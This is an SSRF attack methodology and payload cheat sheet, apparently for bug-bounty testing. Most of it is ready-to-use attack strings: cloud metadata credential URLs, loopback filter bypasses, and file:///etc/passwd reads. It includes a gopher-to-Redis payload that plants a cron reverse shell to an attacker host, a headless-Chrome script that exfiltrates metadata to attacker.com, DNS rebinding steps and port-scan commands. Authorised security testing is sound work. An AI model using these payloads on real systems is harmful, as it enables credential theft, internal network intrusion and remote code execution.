# SSRF — Server-Side Request Forgery

## Overview
SSRF tricks the server into making HTTP requests to unintended destinations — internal services, cloud metadata endpoints, or other external systems — using the server's own identity and trust level.

---

## Why It Happens
- Applications fetch user-supplied URLs without allowlist validation
- URL parsers are inconsistent across languages/libraries (bypass opportunities)
- Internal services trust requests from the application server without further auth
- Cloud metadata endpoints (`169.254.169.254`) accessible from application servers

---

## Testing Mindset
- The server is the attacker's proxy — it can reach things your browser cannot
- Cloud environments are the highest-impact target: metadata API = credentials = cloud takeover
- Developers often block `localhost` but forget `0.0.0.0`, `[::]`, `127.0.0.1` in decimal form
- Blind SSRF (no response returned) still has value: internal port scanning, OOB data exfiltration
- Think about every feature that fetches a remote resource: webhooks, link previews, PDF generation, import from URL, avatars from URL

---

## Where To Test
- Webhook URL configuration
- "Import from URL" features
- Link preview / unfurl functionality
- PDF / screenshot generation
- Avatar/image URL fields
- Integration callbacks (Slack, Zapier, etc.)
- XML / SVG processing (XXE → SSRF)
- DNS lookup / ping tools in admin panels
- OAuth `redirect_uri` (SSRF on redirect)
- File conversion tools
- Email template `img src` fields
- API proxy endpoints (`/api/proxy?url=`)

---

## Testing Methodology

### Step 1 — Identify URL Input Points
- Search all requests for parameters containing URLs, domains, IPs, or paths: `url=`, `src=`, `href=`, `endpoint=`, `callback=`, `target=`, `redirect=`, `fetch=`, `load=`, `uri=`
- Test both explicit URL params and implicit ones (e.g., XML external entities)

### Step 2 — Test for Basic SSRF
- Point the parameter to Burp Collaborator or interactsh:
  ```
  url=https://YOUR_COLLABORATOR_ID.oastify.com
  ```
- Check for incoming HTTP/DNS requests in Collaborator
- Even DNS-only hits confirm blind SSRF

### Step 3 — Target Cloud Metadata Endpoints
```
# AWS
http://169.254.169.254/latest/meta-data/
http://169.254.169.254/latest/meta-data/iam/security-credentials/

# GCP
http://metadata.google.internal/computeMetadata/v1/
http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token

# Azure
http://169.254.169.254/metadata/instance?api-version=2021-02-01
```

### Step 4 — Target Internal Services
- Scan common internal ports by checking response differences:
  ```
  http://127.0.0.1:22    → SSH banner
  http://127.0.0.1:3306  → MySQL
  http://127.0.0.1:6379  → Redis
  http://127.0.0.1:8080  → Internal admin
  http://127.0.0.1:9200  → Elasticsearch
  http://127.0.0.1:5984  → CouchDB
  http://127.0.0.1:11211 → Memcached
  ```

### Step 5 — Bypass Filters
**IP obfuscation:**
```
# Decimal: 127.0.0.1 = 2130706433
http://2130706433/

# Hex: 127.0.0.1 = 0x7f000001
http://0x7f000001/

# Octal:
http://0177.0.0.1/

# IPv6 loopback
http://[::1]/
http://[::ffff:127.0.0.1]/

# Short-hand
http://127.1/
http://0/
```

**Domain-based bypasses:**
```
# Redirect-based: host a redirect on your server
http://attacker.com/redirect → 302 → http://169.254.169.254/...

# DNS rebinding: domain resolves to external IP first, then internal
# Subdomain of your domain pointing to 127.0.0.1
http://localhost.attacker.com/  (resolve to 127.0.0.1)

# Common bypass domains
http://localtest.me/
http://127.0.0.1.nip.io/
```

**Scheme-based:**
```
file:///etc/passwd
dict://127.0.0.1:6379/INFO
gopher://127.0.0.1:6379/_INFO%0D%0A
ftp://127.0.0.1:21/
```

### Step 6 — Blind SSRF Escalation
- If you get a DNS hit but no HTTP response, try:
  - Timing-based internal port scan (slow response = open port)
  - Out-of-band data exfiltration via DNS: `http://data.attacker.com/` where `data` encodes stolen content
  - Gopher protocol to interact with TCP services

### Step 7 — gopher:// → Internal Redis / Memcached → RCE
`gopher://` lets you send arbitrary bytes to a raw TCP service — turn a fetch into attacker-controlled commands. Each `%0d%0a` is a CRLF the service parses as a new command.

**Redis → write a cron job / webshell (RCE):**
```
gopher://127.0.0.1:6379/_%0d%0a
  CONFIG SET dir /var/spool/cron/%0d%0a
  CONFIG SET dbfilename root%0d%0a
  SET x "\n\n*/1 * * * * bash -i >& /dev/tcp/ATTACKER/4444 0>&1\n\n"%0d%0a
  SAVE%0d%0a
```
Or write a PHP webshell into the webroot (`CONFIG SET dir /var/www/html`, `dbfilename shell.php`). Also `SLAVEOF ATTACKER 6379` → load a malicious module.

**Memcached → store/overwrite cache entries (session/object poisoning):**
```
gopher://127.0.0.1:11211/_%0d%0aset%20poisoned%200%200%204%0d%0aPWND%0d%0a
```
- **Generate these with `gopherus`** — pick `redis`/`mysql`/`smtp`/`fastcgi` and it emits the fully URL-encoded gopher string:
```bash
python3 gopherus.py --exploit redis
```
- FastCGI (`gopher://127.0.0.1:9000`) → PHP RCE on PHP-FPM; SMTP (`:25`) → send internal mail; PostgreSQL/MySQL handshakes also scriptable

### Step 8 — DNS Rebinding (step-by-step)
Beats "resolve the host, validate the IP, then fetch" (TOCTOU between validation and use):
1. Control a domain with a DNS record you can flip (use `rebinder`, `singularity`, or a 1.1.1.1/127.0.0.1 A-record rotator like `make-me-a-rebinder` / `rbndr.us`)
2. Set a very low TTL (0–1s)
3. First resolution → returns a **public** IP → passes the allowlist/validator
4. Server re-resolves on the actual fetch → now returns **169.254.169.254** / **127.0.0.1** → request hits the internal target
```
url=http://7f000001.c0a80001.rbndr.us/latest/meta-data/   # flips between the two IPs
url=http://ssrf.attacker.com/   (TTL 0, A record toggled public→internal)
```
- Increase hit rate by sending the request repeatedly so one lands after the record flips
- Works even when the app correctly rejects literal internal IPs

### Step 9 — PDF Renderer / Headless-Chrome SSRF
HTML→PDF and screenshot features render attacker HTML **server-side**, giving SSRF (and local file read) via the renderer:
```html
<iframe src="http://169.254.169.254/latest/meta-data/iam/security-credentials/"></iframe>
<img src="http://169.254.169.254/latest/meta-data/">
<iframe src="file:///etc/passwd" width=1000 height=1000></iframe>
<link rel=attachment href="file:///etc/passwd">
<script>
  // headless Chrome executes JS — exfil fetched internal content
  fetch('http://169.254.169.254/latest/meta-data/')
    .then(r=>r.text()).then(t=>location='http://attacker.com/?d='+btoa(t));
</script>
<x xmlns:xi="http://www.w3.org/2001/XInclude">
  <xi:include href="file:///etc/passwd" parse="text"/></x>
```
- Inject via any field that lands in the PDF/screenshot: invoice notes, profile bio, markdown, report title, address
- If JS runs (wkhtmltopdf older / headless Chrome / Puppeteer) you get full fetch+exfil, not just static embeds
- Confirm by reading the rendered PDF/image for the captured metadata or `/etc/passwd` content

### Step 10 — Blind SSRF Confirmation via Timing
When no response and no OOB channel is available:
- Diff response time: `http://127.0.0.1:OPEN_PORT` (fast connect) vs a filtered/closed port (hangs to timeout) vs `http://10.255.255.1` (no route, immediate or long)
- Sweep ports and bucket by latency to map internal services blind
- Use a non-routable IP as the "closed" baseline; a consistently faster host:port = open internal service
```bash
# ffuf with -maxtime per request; sort by response time
ffuf -u "https://target/fetch?url=http://127.0.0.1:FUZZ/" -w ports.txt -maxtime-job 5 -o out.json
```

### Step 11 — AWS IMDSv2 (token-first metadata)
IMDSv2 requires a PUT to get a token, then a GET with that token header — a plain GET SSRF returns `401`. You need an SSRF primitive that can set a header or issue a PUT:
```
# 1) Obtain token (PUT, custom header)
PUT http://169.254.169.254/latest/api/token
Header: X-aws-ec2-metadata-token-ttl-seconds: 21600

# 2) Use it
GET http://169.254.169.254/latest/meta-data/iam/security-credentials/<role>
Header: X-aws-ec2-metadata-token: <token>
```
- If the SSRF only allows GET and no custom headers, IMDSv2 blocks you — report the attempt and pivot to other internal services
- gopher:// can craft the raw PUT+headers if the fetch honors `gopher://`
- GCP/Azure still need their header (`Metadata-Flavor: Google` / `Metadata: true`) — same "can I set a header?" question

---

## Practical Test Cases

- `url=http://169.254.169.254/latest/meta-data/iam/security-credentials/` (AWS creds)
- `url=http://127.0.0.1:8080/admin` (internal admin panel)
- `url=http://2130706433/` (decimal IP bypass)
- `url=http://[::1]/` (IPv6 bypass)
- `url=http://attacker.com/redirect` (open redirect to internal via 302)
- `url=file:///etc/passwd` (file scheme)
- `url=gopher://127.0.0.1:6379/_FLUSHALL%0D%0A` (Redis via gopher)
- `url=http://metadata.google.internal/computeMetadata/v1/` with `Metadata-Flavor: Google` header
- `url=http://localhost.attacker.com/` (DNS rebinding)
- Add `X-Forwarded-For: 127.0.0.1` alongside SSRF to access localhost-only endpoints
- Test webhook: configure webhook URL to point at Collaborator; check if triggered on expected events
- `gopherus --exploit redis` payload via `url=gopher://127.0.0.1:6379/_...` → cron/webshell RCE
- DNS rebinding: `url=http://<pub>.<internal>.rbndr.us/latest/meta-data/` with TTL 0, repeat until it flips
- PDF/screenshot field: inject `<iframe src="http://169.254.169.254/...">` or `file:///etc/passwd`, read the output
- Blind timing: diff `127.0.0.1:OPEN` vs closed port vs non-routable IP to map internal ports
- IMDSv2: if you can set headers, PUT `/latest/api/token` then GET creds with the token header

---

## Burp Suite Testing

- **Collaborator**: embed in every URL-like parameter; monitor for HTTP/DNS callbacks
- **Repeater**: manually test bypass variants
- **Intruder**: fuzz internal IP ranges and port numbers
  ```
  Payload: 192.168.0.§1§ with numbers 1-254
  ```
- **Scanner**: active scan often detects SSRF via Collaborator

---

## Automation Ideas

- `ssrfmap` — automated SSRF exploitation
- `gopherus` — generate gopher payloads for Redis, MySQL, SMTP
- `interactsh` — OOB callback listener
- `ffuf` for internal port scanning via SSRF:
  ```bash
  ffuf -u "https://target.com/fetch?url=http://127.0.0.1:FUZZ/" \
    -w ports.txt -mc 200,302 -fs <baseline_size>
  ```

---

## Common Developer Mistakes

- Blocking `localhost` and `127.0.0.1` but not `0.0.0.0`, `[::]`, decimal/hex forms
- Parsing URL host from user input with regex instead of a proper URL parser
- Allowlisting by checking if URL *starts with* `https://trusted.com` (bypass: `https://trusted.com.attacker.com`)
- Allowlisting domain but following redirects to restricted hosts
- Only checking initial URL, not redirected destination

---

## Real Bug Bounty Scenarios

- **Webhook SSRF → AWS creds**: webhook URL pointed at `169.254.169.254/latest/meta-data/iam/security-credentials/ROLE` — IAM credentials returned in webhook response log
- **PDF generator**: HTML-to-PDF feature renders `<iframe src="http://169.254.169.254/">` — metadata page captured in PDF
- **Import from URL**: `import_url=http://[::1]:6379/` — Redis response leaked in error message
- **Blind SSRF port scan**: timing differences between open/closed ports on `127.0.0.1` reveal internal service topology
- **gopher → Redis RCE**: `gopher://127.0.0.1:6379/_` writing a cron entry via `CONFIG SET dir/dbfilename` + `SAVE` yields reverse-shell RCE on the app server
- **DNS rebinding past a validator**: app correctly rejects internal IPs but re-resolves an attacker domain whose record flips to `169.254.169.254` after validation → metadata credentials
- **Headless-Chrome PDF SSRF**: invoice-notes field rendered by Puppeteer runs `fetch()` to the metadata endpoint and exfils IAM creds into the PDF
- **IMDSv2 via header-capable SSRF**: a proxy endpoint that forwards custom headers lets the attacker complete the PUT-token→GET-creds flow despite IMDSv2

---

## Chaining Opportunities

- **SSRF + XXE**: external entity pointing to internal URL
- **SSRF + Open Redirect**: redirect to SSRF bypass internal filters
- **SSRF + Cloud Metadata**: AWS credentials → full cloud account takeover
- **SSRF + Redis/Memcached**: write to cache, potentially poison sessions
- **SSRF → RCE**: interact with internal services (Redis SLAVEOF, Gopher payloads)

---

## Reporting Notes

- **Impact**: internal network access, credential theft, cloud account takeover
- **Evidence**: response containing internal service data or Collaborator callback proof
- **Severity**: P1 if cloud credentials or internal service interaction; P2 if blind SSRF confirmed; P3 if DNS-only

---

## References

- [PortSwigger SSRF](https://portswigger.net/web-security/ssrf)
- [PayloadsAllTheThings SSRF](https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/Server%20Side%20Request%20Forgery)
- [gopherus](https://github.com/tarunkant/Gopherus)
- [Singularity (DNS rebinding)](https://github.com/nccgroup/singularity)
- [rbndr DNS rebinding service](https://github.com/taviso/rbndr)
- [AWS IMDSv2 docs](https://docs.aws.amazon.com/AWSEC2/latest/UserGuide/configuring-instance-metadata-service.html)
